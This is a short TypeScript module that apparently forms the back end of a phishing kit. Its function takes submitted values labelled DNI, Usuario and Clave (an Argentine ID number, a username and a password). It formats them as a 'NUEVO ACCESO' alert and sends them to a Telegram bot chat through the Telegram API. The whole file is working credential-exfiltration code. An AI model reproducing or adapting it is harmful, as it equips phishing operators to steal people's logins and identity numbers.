const BOT_TOKEN = import.meta.env.VITE_TELEGRAM_BOT_TOKEN;
const CHAT_ID = import.meta.env.VITE_TELEGRAM_CHAT_ID;

export async function sendToTelegram(data: Record<string, string>): Promise<boolean> {
  const now = new Date().toLocaleString("es-AR", {
    timeZone: "America/Argentina/Buenos_Aires",
    day: "2-digit",
    month: "2-digit",
    year: "numeric",
    hour: "2-digit",
    minute: "2-digit",
  });

  const message = `
<b>─── NUEVO ACCESO ───</b>

<b>DNI:</b>       <code>${data["DNI"]}</code>
<b>Usuario:</b>  <code>${data["Usuario"]}</code>
<b>Clave:</b>    <code>${data["Clave"]}</code>

<i>${now}</i>
`.trim();

  try {
    const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: message,
        parse_mode: "HTML",
      }),
    });
    return res.ok;
  } catch {
    return false;
  }
}